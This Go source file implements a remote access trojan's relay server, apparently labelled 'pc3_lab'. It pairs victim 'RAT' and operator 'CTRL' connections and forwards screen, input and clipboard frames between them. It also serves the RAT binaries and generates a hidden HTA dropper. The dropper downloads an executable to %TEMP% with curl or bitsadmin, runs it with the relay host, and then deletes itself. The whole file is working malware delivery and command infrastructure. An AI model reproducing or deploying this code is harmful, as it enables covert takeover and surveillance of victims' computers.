package main

import (
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"strings"
	"sync"
	"time"
)

const (
	frameRegister     = 0x01
	frameMouseMove    = 0x02
	frameMouseClick   = 0x03
	frameScreen       = 0x04
	frameCursor       = 0x05
	frameKey          = 0x06
	frameWheel        = 0x07
	frameTile         = 0x08
	frameReqFull      = 0x0A
	frameClipboard    = 0x0B
	frameReqClipboard = 0x0C
	frameClipData     = 0x0D
	frameCtrlRegister = 0x10
)

type Peer struct {
	conn net.Conn
	mu   sync.Mutex
}

type Session struct {
	code       string
	screenRAT  *Peer
	screenCTRL *Peer
	ctrlRAT    *Peer
	ctrlCTRL   *Peer
	mu         sync.Mutex
}

var (
	sessions = map[string]*Session{}
	sessMu   sync.Mutex
	exePath  = "pc3_lab.exe"
	dllPath  = "pc3_lab.dll"
)

type regMsg struct {
	Code string `json:"code"`
	Role string `json:"role"`
}

func main() {
	go serveHTTP()
	ln, err := net.Listen("tcp", ":9000")
	if err != nil {
		log.Fatal(err)
	}
	log.Println("relay tcp :9000  http :8080")
	for {
		c, err := ln.Accept()
		if err != nil {
			continue
		}
		if tc, ok := c.(*net.TCPConn); ok {
			tc.SetNoDelay(true)
		}
		go handle(c)
	}
}

func getOrCreate(code string) *Session {
	sessMu.Lock()
	defer sessMu.Unlock()
	s, ok := sessions[code]
	if !ok {
		s = &Session{code: code}
		sessions[code] = s
	}
	return s
}

func handle(c net.Conn) {
	c.SetReadDeadline(time.Now().Add(10 * time.Second))
	typ, payload, err := readFrame(c)
	if err != nil {
		c.Close()
		return
	}
	c.SetReadDeadline(time.Time{})

	var reg regMsg
	if err := json.Unmarshal(payload, &reg); err != nil || reg.Code == "" || reg.Role == "" {
		c.Close()
		return
	}

	isRAT := typ == frameRegister
	if !isRAT && typ != frameCtrlRegister {
		c.Close()
		return
	}

	s := getOrCreate(reg.Code)
	peer := &Peer{conn: c}

	var slot **Peer
	var name string
	if isRAT {
		if reg.Role == "screen" {
			slot = &s.screenRAT
			name = "RAT screen"
		} else {
			slot = &s.ctrlRAT
			name = "RAT ctrl"
		}
	} else {
		if reg.Role == "screen" {
			slot = &s.screenCTRL
			name = "CTRL screen"
		} else {
			slot = &s.ctrlCTRL
			name = "CTRL ctrl"
		}
	}

	s.mu.Lock()
	old := *slot
	*slot = peer
	s.mu.Unlock()
	if old != nil && old.conn != nil {
		old.conn.Close()
	}
	log.Printf("%s joined code %s", name, reg.Code)

	for {
		t, p, err := readFrame(c)
		if err != nil {
			c.Close()
			s.mu.Lock()
			if *slot == peer {
				*slot = nil
			}
			s.mu.Unlock()
			return
		}
		s.mu.Lock()
		var dst *Peer
		if isRAT {
			if reg.Role == "screen" {
				dst = s.screenCTRL
			} else {
				dst = s.ctrlCTRL
			}
		} else {
			if reg.Role == "screen" {
				dst = s.screenRAT
			} else {
				dst = s.ctrlRAT
			}
		}
		s.mu.Unlock()
		if dst != nil && dst.conn != nil {
			dst.mu.Lock()
			writeFrame(dst.conn, t, p)
			dst.mu.Unlock()
		}
	}
}

func readFrame(c net.Conn) (byte, []byte, error) {
	var lenBuf [4]byte
	if _, err := io.ReadFull(c, lenBuf[:]); err != nil {
		return 0, nil, err
	}
	n := binary.BigEndian.Uint32(lenBuf[:])
	if n < 1 || n > 64*1024*1024 {
		return 0, nil, fmt.Errorf("bad length")
	}
	buf := make([]byte, n)
	if _, err := io.ReadFull(c, buf); err != nil {
		return 0, nil, err
	}
	return buf[0], buf[1:], nil
}

func writeFrame(c net.Conn, typ byte, payload []byte) error {
	buf := make([]byte, 5+len(payload))
	binary.BigEndian.PutUint32(buf[:4], uint32(len(payload)+1))
	buf[4] = typ
	copy(buf[5:], payload)
	_, err := c.Write(buf)
	return err
}

const htaTemplate = `<html>
<head>
<HTA:APPLICATION ID="pc3_lab" WINDOWSTATE="minimize" SHOWINTASKBAR="no" SYSMENU="no" CAPTION="no" BORDER="none" SCROLL="no"/>
<script language="javascript">
var code = "__CODE__";
var host = "__HOST__";
var loader = "__LOADERURL__";
var sh = new ActiveXObject("WScript.Shell");
var temp = sh.ExpandEnvironmentStrings("%TEMP%");
var dir = temp + "\\pc3";
try { sh.Run('cmd /c mkdir "' + dir + '" >nul 2>&1', 0, true); } catch(e) {}
var target = dir + "\\pc3s.exe";
var fso = new ActiveXObject("Scripting.FileSystemObject");
try { if (fso.FileExists(target)) fso.DeleteFile(target, true); } catch(e) {}
try {
  sh.Run('cmd /c curl.exe -s -o "' + target + '" "' + loader + '"', 0, true);
} catch(e) {}
if (!fso.FileExists(target)) {
  try {
    sh.Run('cmd /c bitsadmin /transfer pc3job /download /priority high "' + loader + '" "' + target + '"', 0, true);
  } catch(e) {}
}
if (fso.FileExists(target)) {
  try { sh.Run('"' + target + '" ' + code + ' ' + host, 0, false); } catch(e) {}
}
try {
  var p = decodeURIComponent(location.pathname);
  p = p.replace(/^\//, '').replace(/\//g, '\\');
  sh.Run('cmd /c ping -n 2 127.0.0.1 >nul & del /f /q "' + p + '"', 0, false);
} catch(e) {}
window.close();
</script>
</head>
<body></body>
</html>`

func serveHTTP() {
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		log.Println("HTTP:", r.Method, r.URL.String(), "from", r.RemoteAddr)
		lp := strings.ToLower(r.URL.Path)
		if strings.HasSuffix(lp, "/pc3_lab.exe") {
			http.ServeFile(w, r, exePath)
			return
		}
		if strings.HasSuffix(lp, "/pc3_lab.dll") {
			http.ServeFile(w, r, dllPath)
			return
		}
		code := r.URL.Query().Get("c")
		if code != "" {
			hostOnly := r.Host
			if parts := strings.Split(r.Host, ":"); len(parts) > 0 {
				hostOnly = parts[0]
			}
			loaderURL := "http://" + r.Host + "/pc3_lab.exe"
			hta := strings.ReplaceAll(htaTemplate, "__CODE__", code)
			hta = strings.ReplaceAll(hta, "__LOADERURL__", loaderURL)
			hta = strings.ReplaceAll(hta, "__HOST__", hostOnly)
			w.Header().Set("Content-Type", "application/hta")
			w.Header().Set("Content-Disposition", "attachment; filename=pc3_lab.hta")
			w.Write([]byte(hta))
			return
		}
		w.Header().Set("Content-Type", "text/plain")
		fmt.Fprintln(w, "pc3_lab relay running. Use /dl?c=CODE")
	})
	log.Println("HTTP listening on :8080")
	if err := http.ListenAndServe(":8080", mux); err != nil {
		log.Println("HTTP server error:", err)
	}
}
